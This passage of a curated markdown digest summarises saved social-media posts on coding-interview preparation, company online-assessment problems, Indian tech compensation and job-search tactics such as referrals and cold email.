  - **Essence:** Abhishek's X article 'I conducted 50+ interviews at Google. Here is how to pass.' argues that after 50+ technical interviews he noticed specific patterns separating candidates, and breaks down the 5 major areas where most ... (excerpt truncated in the record). No reply discussion is captured; 498 likes, 989 bookmarks and 49K views.
  - **Takeaway:** A first-person Google interviewer's breakdown of what actually separates candidates - heavily bookmarked prep reading.
  - 🏷 google, interview-tips, technical-interview, hiring
- **[LeetCode problems that double as system design prep](https://x.com/pulkit_mittal_/status/2005965532936519711)**  
  `pulkit mittal` · `2025-12-30` · `10 replies · 84 reposts · 527 likes · 90.1K views · 1.2K …`
  - **Essence:** Pulkit maps LeetCode problems to the system design concepts they teach, drawn from 10+ top-company interviews: Kth largest -> leaderboards, top-K frequent -> trending, median from a data stream -> live stats, sliding window maximum -> rate limiting, LRU cache -> in-memory cache/CDN, hit counter -> API rate limiting, merge intervals -> booking systems, Design Twitter -> feed generation, task scheduler, logger rate limiter and more. His thread admits he edited the post and jokes about LRU eviction ('I hope you don't evict that you got the job'). Replies include a joke about using LRU cache to explain interview brain capacity - got the job and a laugh; 527 likes and 1,205 bookmarks.
  - **Takeaway:** An efficient dual-purpose prep list covering both DSA and system-design vocabulary.
  - 🏷 system-design, leetcode, interview-prep, dsa
- **[LeetCode sheet for the low-level design (LLD) round](https://x.com/pulkit_mittal_/status/2006347510986780935)**  
  `pulkit mittal` · `2025-12-30` · `4 replies · 58 reposts · 448 likes · 41.9K views · 789 …`
  - **Essence:** Pulkit shares the LeetCode problem sheet that prepares for the LLD round involving classes, interfaces and constraints: LRU Cache (cache interface, eviction policy, O(1) design), Design Parking System (object modeling, enums), Browser History (state, undo/redo), HashMap (buckets, collisions), Circular Queue, Hit Counter, Underground System, Authentication Manager (token lifecycle, expiry), Logger Rate Limiter, Design File System and more. It quote-posts his system-design list; no discussion is captured; 448 likes and 789 bookmarks.
  - **Takeaway:** A ready-made LLD drill list mapped to the design patterns interviewers ask about.
  - 🏷 lld, design-patterns, interview-prep, oop
- **[Design problems that start in HLD and dive into low-level code](https://x.com/pulkit_mittal_/status/2006684446926450987)**  
  `pulkit mittal` · `2025-12-31` · `4 replies · 28 reposts · 283 likes · 79.4K views · 515 …`
  - **Essence:** Pulkit says good design rounds start with HLD and then dive into low-level implementation, so he lists problems covering both: rate limiter (token/leaky bucket strategies + distributed counters, consistency, clock skew), in-memory Redis-like cache (eviction + sharding, replication, persistence), message queue (observer pattern + ordering, durability, backpressure), notification system (retry logic + fan-out, failure handling), job scheduler (worker pool + Kafka, fault tolerance), URL shortener (idempotency + ID generation) and more. It quote-posts his LLD sheet; no discussion is captured; 283 likes and 515 bookmarks.
  - **Takeaway:** A problem set spanning both halves of a design round - the pairing most interviewers actually run.
  - 🏷 hld, lld, system-design, interview-prep
- **[Three approaches to CSES 'Minimizing Coins' (dynamic programming)](https://x.com/animeshsingh38/status/1977416949404754219)**  
  `Animesh Chouhan` · `2025-10-12` · `2 replies · 19 likes · 1.5K views · 7 bookmarks`
  - **Essence:** Animesh walks through different approaches to the CSES problem 'Minimizing Coins': given n coins with positive values, find the minimum number of coins to make a target sum (coins {1,5,7}, amount 11 -> 5+5+1 = 3 coins). His thread links the CSES task and says he used ray.so for individual snippets and then combined them with GIMP. The one reply asks how he writes his code snippets in that format; 19 likes and 7 bookmarks.
  - **Takeaway:** A clean visual breakdown of a classic unbounded-knapsack DP problem - plus the snippet-tooling answer.
  - **Try it:** [cses.fi/problemset/task/1634](https://cses.fi/problemset/task/1634/) · [ray.so](https://ray.so)
  - 🏷 dp, cses, interview-prep, code-snippets
- **[LeetCode contest problem appeared in Amazon's SDE OA](https://x.com/avlmp03/status/1964599099749253309)**  
  `Aman 🧑‍💻` · `2025-09-07` · `13 replies · 640 likes · 43.2K views`
  - **Essence:** OP points out that problem 3 of today's LeetCode contest was asked directly in Amazon's SDE OA two months ago. Replies identify the technique as nearest-greater-left/right with a simple monotonic stack, some call it easy while others admit they only got brute force or reused trapping-rain-water code, one is encouraged to start contests, and another complains that SDE and SDE-intern OAs reuse the same questions.
  - **Takeaway:** Evidence that contest problems recycle into OAs - do recent contests before interviewing.
  - 🏷 leetcode, amazon oa, monotonic stack, interview prep
- **[One tip per like: a heuristic/bot programming contest masterclass](https://x.com/FakePsyho/status/1605570944537280512)** ⭐  
  `Psyho` · `2022-12-21` · `20 replies · 2K likes · 243.7K views`
  - **Essence:** OP runs an experiment - one tip per like in 24 hours - and delivers a numbered masterclass on heuristic and bot contests: a disclaimer that 280 characters can't hold 15 years of experience, a free tip that everyone struggles with different subjects, that week-long contests leave time to do all your research during the contest (unlike CP, where you train for years), that you never need advanced math because you can always write simulation code (only Bayes' theorem excepted, 'I don't know calculus'), that beam search and simulated annealing are the only two techniques really worth knowing, that touch typing is priority #1 (10-30 hours to learn), the difference between H and B contests, and …
  - **Takeaway:** Dense, experience-backed competitive-programming advice from someone with ~200 contests of context.
  - 🏷 competitive programming, heuristics, topcoder, optimization, contest tips
- **[DSA Day 8: implementing Radix Sort in JavaScript](https://x.com/Piyushkr_prog/status/1798065673870196792)**  
  `Piyush Kumar` · `2024-06-04` · `1 reply · 12 likes · 8.1K views`
  - **Essence:** OP logs day 8 of his JavaScript DSA grind - a working Radix Sort implementation showing digit-by-digit passes for optimal results - tagged with DSA and coding-journey hashtags, and the self-thread points to his 'JS Daily Grind Mastering DSA' repository on GitHub (link not captured). No replies or discussion were captured.
  - **Takeaway:** Minor practice-log tweet; the value is the JS DSA repo it points to.
  - 🏷 radix sort, javascript, dsa, daily practice
- **[Top GitHub repositories for job prep and upskilling](https://x.com/saumya1singh/status/1782280401517683104)**  
  `Saumya Singh` · `2024-04-22` · `19 replies · 509 likes · 70.1K views`
  - **Essence:** OP shares a bookmark-worthy set of GitHub repositories for job preparation and upskilling: donnemartin/system-design-primer for system design interviews, jwasham/coding-interview-university as a complete CS study plan, practical-tutorials/project-based-learning for learning by building, EbookFoundation/free-programming-books for free programming books, freeCodeCamp to learn to code, an unnamed data science repository, and facebook/react for the popular UI library. No reply digest was captured despite 19 replies.
  - **Takeaway:** All-in-one repo shopping list covering both interview prep and general upskilling.
  - **Try it:** [github.com/donnemartin/system-design-primer](https://github.com/donnemartin/system-design-primer) · [github.com/jwasham/coding-interview-university](https://github.com/jwasham/coding-interview-university) · [github.com/practical-tutorials/project-based-learnin …](https://github.com/practical-tutorials/project-based-learning) · [github.com/EbookFoundation/free-programming-books](https://github.com/EbookFoundation/free-programming-books)
  - 🏷 system design, interview prep, github, study plan
- **[The most underrated competitive programming playlist](https://x.com/divyaporwal_/status/2009235882692497623)** ⭐  
  `Divya Porwal` · `2026-01-08` · `10 replies · 834 likes · 32.3K views`
  - **Essence:** OP calls a playlist the most underrated for competitive programming and says she learned segment trees from it; the self-thread shares the link, reveals the creator (Priyansh, a college senior, and the playlist is by Chirag Jain), and says a friend who is a Codeforces master told her about it in college. Replies agree it is so underrated they had never heard of it, others confirm it was the playlist everyone followed in their college, ask for a DP playlist and for the link, request a Java version, and add another top-notch recommendation.
  - **Takeaway:** Crowd-validated CP playlist (1,101 bookmarks) - segment trees and beyond.
  - 🏷 competitive programming, segment tree, playlist, codeforces, dsa
- **[This repeatable problem was in my Microsoft OA](https://x.com/who_shiv4m/status/1983840119774966105)**  
  `Don't be Shivam` · `2025-10-30` · `6 replies · 255 likes · 15K views`
  - **Essence:** OP says a variant of this Codeforces problem (contest 1398, problem C) was asked in his Microsoft OA and calls it a very repeatable concept everyone should understand; the self-thread links the problem and tells his Hindi-speaking audience to stop bookmarking and go solve it now since it is easy. No reply digest was captured despite six replies.
  - **Takeaway:** Direct OA-to-contest mapping - solve this before Microsoft-style OAs.
  - **Try it:** [codeforces.com/contest/1398/problem/C](https://codeforces.com/contest/1398/problem/C)
  - 🏷 microsoft oa, codeforces, interview prep, prefix sums, dsa
- **[Recent SDE-1 interview experience (screenshots)](https://x.com/shregupta89/status/2024435731289296993)**  
  `Shreya Gupta` · `2026-02-19` · `0 replies · 22 likes · 3.9K views`
  - **Essence:** OP replies to her own earlier post about Intuit paying around Rs32L CTC - more than FAANG - with 'This is the recent interview experience for sde-1', attaching two screenshots of the process (the screenshots were not transcribed, so the actual rounds are not recoverable from the capture). There were no replies and only one repost, so no discussion exists.
  - **Takeaway:** Pointer to SDE-1 interview screenshots rather than the content itself; details live in the images.
  - 🏷 interview experience, sde-1, intuit, india tech jobs
- **[Yugabyte pays 35-50+ LPA - here are its interview rounds](https://x.com/va_a14/status/2016896482071527808)**  
  `Vaibhav Agarwal` · `2026-01-29` · `2 replies · 70 likes · 3.1K views`
  - **Essence:** OP shares Yugabyte's compensation - around 35+ LPA, and 50+ LPA for more than a year of experience for a software engineer - alongside its interview structure: Round 1 technical is 'design a hit counter' focused on high-concurrency write handling and memory-efficient storage (circular buffers or buckets for time-based counts, then scaling to millions of requests per second with accuracy in a distributed environment); Round 2 covers concurrency and problem solving - thread lifecycle, race conditions - plus designing and implementing a word auto-complete suggestion feature; further rounds are cut off in the capture. Replies say round 2's concurrency and memory-efficiency focus is the real …
  - **Takeaway:** India compensation signal plus a real distributed-systems interview loop breakdown.
  - 🏷 yugabyte, interview process, system design, india salary, concurrency
- **[Interview take-home for an Indian frontier AI lab: inference on hardware (inference-forge)](https://x.com/shashvatsingh05/status/2062819852063248753)**  
  `Shashvat Singh` · `2026-06-05` · `5 replies · 2 reposts · 75 likes · 95K views · 140 bookmarks`
  - **Essence:** Shashvat Singh built a take-home project for an Indian frontier AI lab interview: inference on hardware, a genuinely cool problem statement (repo: inference-forge, an adaptive batch inference pipeline). Self-thread: the lab had a lax AI-use policy but you had to understand what the code meant; praises interviews that skip DSA norms and put you in real problem-solver shoes. Replies: Almichael asks if it was take-home and what the AI policy was; Saurabh says frontier-lab problems are most fun near real systems; Tej jokes every AI-scaffolded project is named 'forge'. 5 replies, 75 likes, 140 bookmarks.
  - **Takeaway:** A concrete inference-on-hardware interview project template; check the repo for batching patterns.
  - **Try it:** [github.com/sh4shv4t/inference-forge](https://github.com/sh4shv4t/inference-forge)
  - 🏷 interviews, inference, take-home, india-ai-labs
- **[Rubrik OA | 2027 Grad | 50+LPA CTC | Double Camera On](https://www.reddit.com/r/Btechtards/comments/1vpqsba/rubrik_oa_2027_grad_50lpa_ctc_double_camera_on/)**  
  `u/Brilliant_Card_447` · `2026-08-16` · `↑24 · 14 comments`
  - **Essence:** OP posts the Rubrik OA problem for 2027 grads (50+ LPA CTC, double-camera proctoring): given N modules each with storage S and exposure E, activate the maximum number of modules so no selected module can compromise another (S[i] > E[i] for all i). Replies mostly ask which college/branch this came from and what the base comp is, while one commenter calls it 'mad easy for Rubrik' and outlines the solution — sort by exposure and greedily take modules whose storage exceeds the current exposure, effectively reverse merge-intervals. Another top reply explains the double-camera setup: a second camera captures your full body, face and hands so you can't cheat.
  - **Takeaway:** A clean, well-scoped greedy/intervals OA problem circulating with the exact 2026 Rubrik format, plus the first-hand explanation of what 'double camera' proctoring actually means.
  - 🏷 rubrik, oa-question, greedy-algorithms, campus-hiring, proctoring
- **[Teradata (OA + Interview Experience)](https://www.reddit.com/r/Btechtards/comments/1ugct8w/teradata_oa_interview_experience/)**  
  `u/RangerEvery1931` · `2026-06-26` · `↑133 · 109 comments`
  - **Essence:** OP writes the finale of his campus-placement series: after rejections from Google, Oracle, Amazon, Samsung and Siemens, Teradata — hiring from his college for the first time and normally an IIT-only recruiter — came through in Week 3 with an OA and interviews that leaned on core CS and projects rather than hard DSA. The 109 replies turn celebratory: readers say they'd been following the daily 'episodes', congratulate him, ask how the internship went and whether they can DM, while a couple of technical comments dig into how to structure the class-based solution he was asked. The thread's dominant sentiment is warm and motivational, with OP insisting his success was luck as much as skill.
  - **Takeaway:** A human, episode-by-episode placement story showing that Week-3 recruiters test core CS/projects over DSA — useful counter-narrative to the usual FAANG-only prep advice.
  - 🏷 campus-placements, teradata, interview-experience, core-cs, rejection-series
- **[Google L3 Interview E2E Process](https://www.reddit.com/r/leetcode/comments/1s8nxsp/google_l3_interview_e2e_process/)**  
  `u/whitew4k3r` · `2026-03-31` · `↑14 · 8 comments`
  - **Essence:** OP walks through his Google L3 loop in India: a referral for Ads wasn't shortlisted, but a recruiter proactively reached out for Google Cloud, asked about prep and gave him two weeks; round 1 was a heap/top-K-with-duplicates design question where he had to go from a two-heap brute force to a vectors-only solution before ultimately being rejected four days after the onsite. Replies clarify the logistics — India location, general SWE role, one week between virtual and onsite, rejection call/email four days later — and ask what he felt he lacked; OP says he prepared 2-3 weeks and believes a small implementation mistake sank him. The thread's takeaway is that even a clean-looking loop can end …
  - **Takeaway:** A realistic end-to-end Google L3 timeline (recruiter outreach → 2 weeks prep → loop → rejection in 4 days) and the reminder that implementation precision decides outcomes.
  - 🏷 google, l3-interview, dsa, interview-process, rejection
- **[Self-promo comment offering free HLD practice on coderden.in](https://www.reddit.com/r/LeetcodeDesi/comments/1r9rwpj/uber_interview/o6fs6q6/)**  
  `u/alphaxtitan` · `2026-02-20` · `↑8 · 10 comments`
  - **Essence:** This is a saved comment on the 'Uber Interview' thread: the commenter plugs his own HLD practice platform coderden.in — common questions in an interactive mode — and offers free Pro access to anyone who helps him clear the Uber interview. Around it, the parent thread's replies carry the real value: people ask what LLD question was asked, whether Uber has a cooldown (yes, 6 months after screening or interview rejection), how to apply (directly via the careers page rather than LinkedIn/Naukri), and one candidate with ~3 YOE describes a loop of screening plus strong DSA, DSA, LLD and a fifth round pending. Another commenter explains Uber usually runs the full loop and then sends the packet to …
  - **Takeaway:** Amid a platform plug, the thread yields concrete Uber intel: 6-month cooldown, careers-page applications, a 4-5 round loop and a hiring-committee decision at the end.
  - **Try it:** [coderden.in](https://coderden.in)
  - 🏷 uber, hld-prep, system-design, interview-cooldown, saved-comment
- **[Tower Research OA | SDE-1 | Asked in 2026 | CTC (starts from 50L+)](https://www.reddit.com/r/LeetcodeDesi/comments/1r80ppl/tower_research_oa_sde1_asked_in_2026_ctcstarts/)**  
  `u/Acrobatic-Nobody-214` · `2026-02-18` · `↑43 · 14 comments`
  - **Essence:** OP drops a screenshot of the graph/tree problem asked in Tower Research's 2026 SDE-1 OA (50L+ CTC). Replies decode it as a Codeforces-style 'destruction of tree' problem and debate solutions: precompute vertex degrees and run a BFS pushing only even-degree nodes, delete the deepest even-degree node so its children flip parity, or model it as an extension of topological sort — with one commenter warning the obvious greedy fails on some cases. Prep advice is blunt: companies are obsessed with graphs, and cracking big HFT/Quant OAs needs hardcore CodeForge grinding because Strivers A2Z alone won't cut it; others ask about eligibility criteria and work-ex requirements.
  - **Takeaway:** A real 2026 HFT OA problem with multiple candidate solutions and the crowd's verdict that contest-style graph grinding, not DSA sheets, is the prep that works.
  - 🏷 tower-research, oa-question, graphs, codeforces, hft-interviews
- **[Selected for Goldman Sachs internship | Interview experience and tips](https://www.reddit.com/r/Btechtards/comments/1n6c5ho/selected_for_goldman_sachs_internship_interview/)** ⭐  
  `u/ButtScholar` · `2025-09-02` · `↑541 · 136 comments`
  - **Essence:** OP, a third-year student from an old IIT from a lower-middle-class family, tells the whole story of landing his dream Goldman Sachs internship: falling for math and physics during COVID, two months of intense DSA plus StatQuest video notes, and building a decoder-only transformer to stand out — with the actual interview write-up in the middle for readers who just want the process. The 136 replies are congratulatory and data-hungry: several press for the stipend and settle on roughly 1.93-1.96 LPM for the CS role and 2.66-2.67 LPM for Quant (OP insists it's higher than the rumored 160k figure), others ask whether it's possible off-campus, how he got so strong at DSA in two months (practice …
  - **Takeaway:** A full ground-up GS internship story with verified stipend numbers (~1.96 LPM CS / ~2.67 LPM Quant) and a reproducible prep recipe.
  - **Try it:** [leetcode.com/problems/trapping-rain-water/descriptio …](https://leetcode.com/problems/trapping-rain-water/description/) · [leetcode.com/problems/rotting-oranges/description](https://leetcode.com/problems/rotting-oranges/description/) · [leetcode.com/problems/frequency-of-the-most-frequent …](https://leetcode.com/problems/frequency-of-the-most-frequent-element/description/) · [leetcode.com/problems/k-th-largest-perfect-subtree-s …](https://leetcode.com/problems/k-th-largest-perfect-subtree-size-in-binary-tree/description/)
  - 🏷 goldman-sachs, internship, stipend, dsa-prep, iit, interview-story
- **[Uber OA | SDE1 | Asked in 2026 | CTC - Can start from 20L+](https://www.reddit.com/r/LeetcodeDesi/comments/1qz6dck/uber_oa_sde1_asked_in_2026_ctc_can_start_from_20l/)**  
  `u/Brilliant_Card_447` · `2026-02-08` · `↑15 · 3 comments`
  - **Essence:** OP shares screenshots of the two questions asked in Uber's 2026 SDE-1 OA (CTC 20L+) as a community contribution because many people are getting the OA daily, and links a YouTube video solution to use only after trying it yourself. The three replies are logistical: when the OA link arrived, and whether it was on-campus or off-campus — OP confirms on-campus. Little discussion of the actual problems happens in-thread.
  - **Takeaway:** A 2026 Uber OA question dump with a self-attempt-first video solution — useful mainly as a question-bank entry.
  - 🏷 uber, oa-question, sde1, campus-hiring, question-bank
- **[OpenAI Software Engineer Interview | Graph DSA Question | Phone Screen | 2026](https://www.reddit.com/r/LeetcodeDesi/comments/1qvxqm7/openai_software_engineer_interview_graph_dsa/)**  
  `u/Brilliant_Card_447` · `2026-02-04` · `↑39 · 3 comments`
  - **Essence:** OP posts screenshots of the graph DSA problem asked in a recent OpenAI phone screen, links to the original r/leetcode thread where it was discussed, and urges people to attempt it before watching the hint video. A top reply recognizes it as a variant of the rotting-oranges/rotten-apple style problem — store per-cell state and the round it got infected, then mark immunity once the infected round is older than the recovery time — noting you never need to track explicit immune states. Another reply just asks how OP keeps getting these opportunities.
  - **Takeaway:** A current OpenAI phone-screen question with an experienced solver's identification of the underlying simulation pattern.
  - 🏷 openai, graph-dsa, phone-screen, interview-question, simulation
- **[After months of disappointment, finally received offers from Google and Atlassian](https://www.reddit.com/r/leetcode/comments/1qteeer/after_months_of_disappointment_finally_received/)** ⭐  
  `u/aestheticgamedev` · `2026-02-01` · `↑599 · 115 comments`
  - **Essence:** OP, laid off from an unknown company, landed Google and Atlassian offers after months of rejections and distills what mattered in onsites: communication, problem-solving approach and correct, clean implementation — plus a core rule that you only truly understand a solution after writing its code under interview conditions, never from reading. For Atlassian he got exact previously-practiced questions (including a middleware router) from a LeetCode high-frequency discussion post, and he recommends recent high-frequency lists as the highest-leverage resource when time-constrained, re-solving hard ones blind when time allows. Replies include a discouraged job-seeker whom OP encourages (599 …
  - **Takeaway:** High-signal offer-post lessons: always code out solutions, mine recent high-frequency question lists, and expect repeat questions at firms with small question banks.
  - **Try it:** [leetcode.com/discuss/post/7537985/atlassian-senior-e …](https://leetcode.com/discuss/post/7537985/atlassian-senior-eng-coding-by-anonymous-w7ab/)
  - 🏷 google, atlassian, interview-lessons, high-frequency-questions, job-search
- **[My interview experiences (Zomato, Google, Tower, NVIDIA) in one Medium article](https://www.linkedin.com/feed/update/urn:li:activity:7487059079362879488)**  
  `Prem Sharma` · `2026-07-26` · `♥150 · 4 comments · 1 repost`
  - **Essence:** Prem says DMs and emails asking about his interviews have become unmanageable, so he compiled them into a single Medium article covering Zomato, NK Securities Research, Google, AlphaGrep, Tower Research Capital, Cisco, Razorpay, Cashfree Payments and NVIDIA — and filed it under his LinkedIn Publications section. The four replies are pure gratitude ('Really helpful, thank you for sharing', 'Super helpful'), with no questions or pushback. The post is a distribution move: one canonical link instead of repeating the same answers.
  - **Takeaway:** One article bundling nine interview write-ups spanning startups, product companies and top quant shops — a compact, high-yield prep read.
  - **Try it:** [medium.com/@premsharma.pkt/my-interview-experience-j …](https://medium.com/@premsharma.pkt/my-interview-experience-journey-as-a-final-year-b-tech-student-prem-sharma-620f73dbca29)
  - 🏷 interview-experience, placement-prep, medium-article, quant-interviews, tech-careers
- **[Rubrik OAs are getting totally insane! Dual-camera proctored now](https://www.linkedin.com/feed/update/urn:li:activity:7475214741708333057)**  
  `Kumar K (Karan)` · `2026-06-23` · `♥659 · 421 comments · 1 repost`
  - **Essence:** Karan warns that Rubrik's OA now uses dual-camera proctoring — one camera in front, one behind the candidate — while the DSA questions get harder and more non-standard to justify the hefty CTC; his hook is 'drop your email in the comments and I'll mail you 100+ Rubrik OA DSA questions asked in 2025-2026'. The tactic works: 421 comments, largely people pasting their email addresses, and his own pinned replies hand out a video solution for the latest problem plus links to his free 51-hour DSA/OA/CP course and training group. Reactions sit at 659 with only one repost, i.e. high-intent comment engagement rather than broadcast reach.
  - **Takeaway:** A textbook lead-magnet post (email-for-question-list) with real engagement numbers, plus confirmation that Rubrik's OA now runs dual-camera proctoring.
  - **Try it:** [training.desiqna.in](https://training.desiqna.in) · [videsiqna.in](https://videsiqna.in/)
  - 🏷 rubrik, oa-prep, dsa, lead-magnet, proctoring
- **[Sometimes even interviewers sweat during DSA interviews](https://www.linkedin.com/feed/update/urn:li:activity:7444665767553490944)**  
  `Anmol A.` · `2026-03-31` · `♥516 · 7 comments · 1 repost`
  - **Essence:** Anmol flips the perspective: when a candidate proposes an unconventional solution, the interviewer has to prove on the spot why it won't work without wasting the candidate's time hunting edge cases, and even debriefs grill you on why you picked that question and that rating. Replies agree and add nuance — interviewers stick to questions where they know every possible solution, not just shiny ones, and the real signal from an unconventional approach is how well the candidate reasons about trade-offs and edge cases, with the discussion itself often more valuable than the answer. The post also plugs his discounted 1:1 DSA mocks on topmate; 516 reactions with only 7 comments.
  - **Takeaway:** Useful reframing for candidates: interviewers fear edge-case ambush too, and reasoning aloud about trade-offs is what gets rated — not the trick answer.
  - 🏷 dsa-interviews, interviewer-perspective, trade-offs, mock-interviews

</details>

<a id="jobs-careers-compensation"></a>

## Jobs, Careers & Compensation (27)

<details><summary><b>Show 27 entries</b> — Hiring posts, referral/job openings, offer comparisons, salary/CTC data, resume/ATS tips, off-campus application advice</summary>

- **[Blind's 1.5k-comment 'worst company you've worked for' thread](https://x.com/jain_harshit/status/2095520438353109190)**  
  `Harshit Jain` · `2026-09-03` · `5 replies · 2 reposts · 101 likes · 13.7K views · 24 …`
  - **Essence:** Harshit Jain points at a Blind thread about the worst company people have worked for that racked up 1,500 comments. His thread jokes it deserves a separate post and that people judge a company on many factors with the manager being just one - 'this is blind, not reddit'. Replies ask which is the best, say we need a proper website to vent, argue culture beats one manager for a valid verdict, ask for the link, and wonder whether any company is missing from the list.
  - **Takeaway:** Light signal on where devs vent about employers and what they weigh (manager vs culture).
  - 🏷 blind, work-culture, company-reviews, careers
- **[Why can't I save one job application and reuse it everywhere?](https://x.com/airwarmedd/status/2034208913508512029)**  
  `Aditi Sharma` · `2026-03-18` · `25 replies · 6 reposts · 221 likes · 23.2K views · 54 …`
  - **Essence:** Aditi vents after 5 Workday applications: why doesn't a tool exist to save your full application once and reuse it across companies when every form asks the same questions? Her thread says she'll try the suggestions and notes she also fills Google/Typeform and records intro videos. Replies offer tools - Simplify chrome extension, Teal, Lazy Apply, greenhouse as an alternative - plus two builders saying they're shipping exactly this (one live by Sunday, tsenta auto-fills Workday forms), and a suggestion to build an agent you verify at the end; 221 likes on 23K views.
  - **Takeaway:** A validated pain point (repetitive ATS forms) with a crowded tool landscape - a live market test for application-autofill products.
  - 🏷 job-applications, workday, ats, job-search-tools, automation
- **[Rippling SDE intern OA - and close to 70 LPA CTC for SDE-1](https://x.com/HelloVyom/status/2022929307119816737)**  
  `Vyom` · `2026-02-15` · `32 replies · 13 reposts · 283 likes · 29K views · 268 …`
  - **Essence:** Vyom posts a Rippling SDE intern OA alongside the claim they pay close to 70 CTC for SDE-1. His thread hedges the number - base itself is 44, commenters report different figures - and notes tougher OAs don't always mean bigger pay (Infosys). Replies debate how much of the 70 CTC is actual liquidity, call it crazy motivation to grind LeetCode, argue tech roles shouldn't be 70k without experience, and ask what 70 CTC even means; 283 likes and 268 bookmarks.
  - **Takeaway:** A comp benchmark plus OA signal for Rippling India - a data point in the high-paying-fresher sweepstakes.
  - 🏷 rippling, compensation, oa, sde-interview, india
- **['The guide to getting a job with cold email' (X article)](https://x.com/benln/status/2018035287851704556)** ⭐  
  `Ben Lang` · `2026-02-01` · `53 replies · 193 reposts · 2.4K likes · 639K views · 6.4K …`
  - **Essence:** Ben Lang's X article 'The guide to getting a job with cold email' opens with things he believes about emailing startups: you can email any company you would like to work for, no matter what - true even if they don't have a job posted on their ... (excerpt truncated in the record). No reply discussion is captured; the post collects 2,401 likes, 6,374 bookmarks and 638K views.
  - **Takeaway:** A heavily-saved cold-email-for-jobs guide from a well-known startup operator - a go-to reference for proactive job hunts.
  - 🏷 cold-email, job-search, startups, career-advice
- **[8 fully-remote companies hiring SDE-1s in India at 25-75 LPA](https://x.com/va_a14/status/2014328796087005491)**  
  `Vaibhav Agarwal` · `2026-01-22` · `5 replies · 19 reposts · 236 likes · 19.3K views · 331 …`
  - **Essence:** Vaibhav lists high-paying companies that hire SDE-1s 100% remote in India with approximate total comp: GitLab 55-75 LPA, Shopify 40-55, Atlassian 35-50, Coinbase 45-65, Stripe 45-70, Elastic 35-55, Automattic 30-45, Zapier 25-40 - no office mandates, no relocation - and asks which remote company you'd aim for. Replies pick Stripe/GitLab/Atlassian ('life is too short to aim low'), one starts preparing sheets for all of them, and another asks what these companies actually look for in profiles (open source?); 236 likes and 331 bookmarks.
  - **Takeaway:** An India remote-comp benchmark across globally distributed companies - a quick calibrator for offers.
  - 🏷 remote-jobs, compensation, india, sde-1
- **[Get paid to train AI on DataAnnotation - $20-30/hour](https://x.com/Timmysofine/status/2013545695320440992)** ⭐  
  `Oluwatimileyin✨🦋` · `2026-01-20` · `97 replies · 486 reposts · 4.2K likes · 531.7K views · 8.1K …`
  - **Essence:** Timmy describes Data Annotation: you apply, take a little test to make sure you understand the idea, then get paid to train AI, with different projects opening up that you can log in and complete whenever; pay starts at $20/hour and he's seen $30 for certain projects. His thread drops the account link and later reveals the catch - you need a paid VPN and a US eSIM number, text-app numbers don't work. Replies ask if it's free to join, joke that getting in requires strong juju, and report error messages; 4,238 likes, 8,135 bookmarks and 531K views.
  - **Takeaway:** A viral side-income lead with the practical barrier surfaced in-thread (US eSIM/VPN) - a useful reality check on AI data work.
  - 🏷 side-income, ai-training, data-annotation, remote-work
- **[How to become a 100 dollar/hour tutor for wealthy Gulf families](https://x.com/grok/status/1987499402936865211)**  
  `Grok` · `2025-11-09` · `2 reposts · 16 likes · 1.3K views · 76 bookmarks`
  - **Essence:** Grok answers how to become a high-paying tutor for wealthy families in the UAE/Saudi Arabia: build qualifications (education/subject degree, teaching certificate like TEFL, experience), network through Bayt.com, Spires or Tutors International plus LinkedIn and expat groups, target elite VVIP clients via agencies or referrals (some pay entry-level tech salaries for 10-20 hrs/week), and handle logistics like a work visa or UAE freelance permit - rates can hit $100+/hour or a fixed monthly amount, with local regs verified. No reply discussion is captured; 16 likes and 76 bookmarks.
  - **Takeaway:** A step-by-step side-career path (Gulf tutoring market) with named platforms and pay ranges.
  - **Try it:** [bayt.com](https://bayt.com)
  - 🏷 tutoring, careers, gulf-jobs, side-income
- **[Coinbase: 45+ LPA for 1yr experience, full interview breakdown](https://x.com/va_a14/status/1981819711529603278)**  
  `Vaibhav Agarwal` · `2025-10-24` · `17 replies · 52 reposts · 1.1K likes · 73.7K views · 714 …`
  - **Essence:** Vaibhav says Coinbase offers more than 45 LPA for engineers with 1+ years of experience, making it one of the highest-paying remote roles in India, and breaks down the SDE interview: a 90-minute CodeSignal OA with 4 medium DSA problems (3 of 4 usually advances), a short recruiter screen, then technical round 1 combining code mocking and DSA focused on clean modular extensible code, ... His thread debunks the myth that you work Diwali - he took a complete week off, as did teammates - and argues the salary goes far in India versus high-cost, high-tax Western locations. Replies call the salary life-changing but warn of personal sacrifices, counter that it's still peanuts relative to Western …
  - **Takeaway:** Comp plus the full interview funnel for Coinbase India - and a real answer on work-life expectations for US-remote roles.
  - 🏷 coinbase, compensation, interview-process, india, remote-work
- **[Reproduce an arXiv paper badly, open source it - beats any certificate](https://x.com/asmah2107/status/1980267508641984633)** ⭐  
  `Ashutosh Maheshwari` · `2025-10-17` · `40 replies · 152 reposts · 2.9K likes · 220K views · 1.6K …`
  - **Essence:** Ashutosh's loop: find a paper on arXiv, build a shitty version of it, open source it on GitHub, write a post explaining why it's shitty - 'that GitHub repo is 100x more valuable than any certificate' - quoting his own take that no AI engineer in their 20s became a 10x developer by just collecting Coursera certificates hoping tutorial magic lands them a job at OpenAI. His thread says just share your work publicly and invites people to post theirs. Replies ask how to frame it for students (detail limitations plus an improvement roadmap), warn the exercise loses its benefit if you do it 100% with Claude Code or Codex, ask whether courses and projects must be a dichotomy, and call it the most …
  - **Takeaway:** Portfolio-over-certificates advice for aspiring AI engineers, with the caveat that agent-coding the exercise defeats the purpose.
  - 🏷 portfolio, ai-engineer, open-source, learning, career-advice
- **[How to actually ask for referrals at big firms vs startups](https://x.com/a_hahahahad/status/1969738332604154061)**  
  `Ahad 🥑` · `2025-09-21` · `21 replies · 1.4K likes · 87.5K views`
  - **Essence:** OP lays out a referral playbook: for MNCs, pull job IDs from the careers page and email employees with just job IDs + resume (nothing extra); for startups, cold DM or email with your CV, why you're relevant, and proof of work (portfolio, GitHub, past projects). In the self-thread he adds that a referral means your resume is directly reviewed by a hiring manager instead of being filtered by an automated system, and that the approach varies by company. Replies add a concrete upgrade - name something specific from the recipient's recent posts/projects so it doesn't read as mass spam - plus questions about how much a referral actually raises your odds and whether game theory is used in quant …
  - **Takeaway:** Split-by-company-type referral script; the 'reference their recent work' reply is the part that makes it work.
  - **Try it:** [http://coldemails.world](http://coldemails.world)
  - 🏷 job referrals, cold email, resume, hiring, career advice
- **[You can just write an email and invent a job](https://x.com/AI_Arav/status/1925301080180564294)** ⭐  
  `Arav Kumar` · `2025-05-21` · `64 replies · 2.4K likes · 198.3K views`
